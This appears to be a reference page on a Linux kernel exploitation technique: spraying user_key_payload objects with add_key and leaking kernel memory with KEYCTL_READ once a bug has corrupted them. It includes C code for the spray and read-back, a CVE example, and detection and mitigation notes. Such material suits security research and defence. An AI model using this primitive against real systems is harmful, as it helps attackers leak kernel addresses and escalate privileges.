# user_key_payload spray

> Use the `add_key` syscall with the "user" key type to spray attacker-controlled `struct user_key_payload` objects across kmalloc caches, then read them back with `KEYCTL_READ` to leak corrupted contents.

## Mechanism

The kernel keyring subsystem lets unprivileged tasks store small blobs via `add_key(2)`. For the `"user"` key type, the payload is held in a `struct user_key_payload`, allocated with `kmalloc` at a size that tracks the user-supplied data length:

```c
struct user_key_payload {
        struct rcu_head rcu;        /* RCU destructor */
        unsigned short  datalen;    /* length of this data */
        char            data[] __aligned(__alignof__(u64)); /* actual data */
};
```

!!! note
    The object satisfies the classic spray invariant: **size is attacker-controlled** (the kernel allocation is `sizeof(struct user_key_payload) + datalen`) and **content past the small header is attacker-controlled** (everything in `data[]`). By varying `datalen`, the same syscall lands objects in `kmalloc-32` through `kmalloc-4k`, so it can target almost any general-purpose slab cache. Crucially, the object is *persistent*: it stays allocated until the key is unlinked/revoked, unlike `msg_msg` or `setxattr` buffers that free immediately.

The leak primitive comes from `KEYCTL_READ`: it copies up to `datalen` bytes of `data[]` back to userspace. If a use-after-free or overflow corrupts an adjacent `user_key_payload` — overwriting `datalen` with a large value, or writing a kernel pointer into `data[]` — reading the key back discloses that out-of-bounds or injected data. This converts a limited write into a memory disclosure.

## Walkthrough

Allocate a spray object of controlled size with the `"user"` key type. `add_key` returns a key serial, which is also the handle for later reads:

```c
#include <sys/syscall.h>
#include <keyutils.h>           /* or raw syscalls */

static inline int key_alloc(char *desc, void *payload, int len)
{
        return syscall(__NR_add_key, "user", desc,
                       payload, len, KEY_SPEC_PROCESS_KEYRING);
}
```

Spray many keys to groom the target cache. Choosing `len` so that
`sizeof(struct user_key_payload) + len` falls into the victim slab is the whole game:

```c
#define N 256
int keys[N];
char payload[0x200];
memset(payload, 'A', sizeof(payload));

for (int i = 0; i < N; i++) {
        char desc[16];
        sprintf(desc, "spray-%d", i);
        keys[i] = key_alloc(desc, payload, 0x1c0); /* -> kmalloc-512 */
        if (keys[i] < 0) { perror("add_key"); break; }
}
```

After the bug corrupts an adjacent payload's `datalen` (now huge) or writes a leaked pointer into `data[]`, read it back:

```c
char out[0x1000];
long n = syscall(__NR_keyctl, KEYCTL_READ, keys[i],
                 out, sizeof(out));
/* n bytes copied; if datalen was overwritten with a large value,
   out[] now contains adjacent kernel heap (OOB read / pointer leak). */
printf("leaked %ld bytes, first qword = %#lx\n", n, *(unsigned long *)out);
```

Expected: the read returns more than the original `0x1c0` bytes when `datalen` is corrupted, and the buffer contains adjacent slab objects — e.g. in the CVE-2022-32250 nf_tables UAF, the address of a `nft_set`'s bindings list was written into the payload and read back from userland to defeat KASLR.

??? example "Freeing on demand"
    `keyctl(KEYCTL_UNLINK, key, keyring)` (or `KEYCTL_REVOKE`) drops the key, which RCU-frees the `user_key_payload`. This gives controlled timing for cross-cache or free-then-reuse setups, similar to other [elastic objects](elastic-objects.md).

## Detection

Unprivileged processes issuing bursts of `add_key("user", ...)` with unusual payload-length distributions, immediately followed by `KEYCTL_READ`, are a heap-grooming signature. `/proc/keys` and the per-user key quota (`/proc/sys/kernel/keys/maxbytes`, `maxkeys`) expose abnormal key population.

## Mitigation

`user.maxbytes`/`user.maxkeys` quotas cap how much can be sprayed per UID, throttling the technique. `CONFIG_SLAB_FREELIST_RANDOM` and `RANDOM_KMALLOC_CACHES` reduce adjacency reliability. Generally the same hardening that applies to any [universal heap spray](universal-heap-spray.md) and [slab grooming](slab-grooming.md) applies here.

## References

- [Settlers of Netlink: Exploiting a limited UAF in nf_tables (CVE-2022-32250) — NCC Group](https://www.nccgroup.com/research/settlers-of-netlink-exploiting-a-limited-uaf-in-nf_tables-cve-2022-32250/)
